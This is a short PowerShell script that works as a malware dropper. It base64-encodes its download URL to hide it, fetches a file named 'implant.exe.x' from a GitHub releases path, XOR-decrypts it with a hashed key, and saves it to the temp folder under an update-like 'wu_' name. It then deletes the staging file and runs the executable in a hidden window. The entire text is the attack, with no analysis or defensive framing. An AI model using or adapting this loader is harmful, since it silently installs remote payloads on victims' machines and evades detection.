$b=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aHR0cHM6Ly9naXRodWIuY29tL2V6end0d2luay1sYW5nL2ZpdmVuaW5lLWRpc3QvcmVsZWFzZXMvbGF0ZXN0L2Rvd25sb2Fk'))
$x=Join-Path $env:TEMP ('wu_' + [guid]::NewGuid().ToString('N') + '.b64')
$p=Join-Path $env:TEMP ('wu_' + [guid]::NewGuid().ToString('N') + '.exe')
curl.exe -fsSL ($b + '/implant.exe.x') -o $x --max-time 180
$d=[Convert]::FromBase64String((Get-Content -Raw $x))
$k=[Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes('fn-dist-7f3a91c2e8b64d05'))
for($i=0;$i -lt $d.Length;$i++){ $d[$i]=$d[$i] -bxor $k[$i%32] }
[IO.File]::WriteAllBytes($p,$d); Remove-Item $x -Force -ErrorAction SilentlyContinue
Start-Process -FilePath $p -WindowStyle Hidden
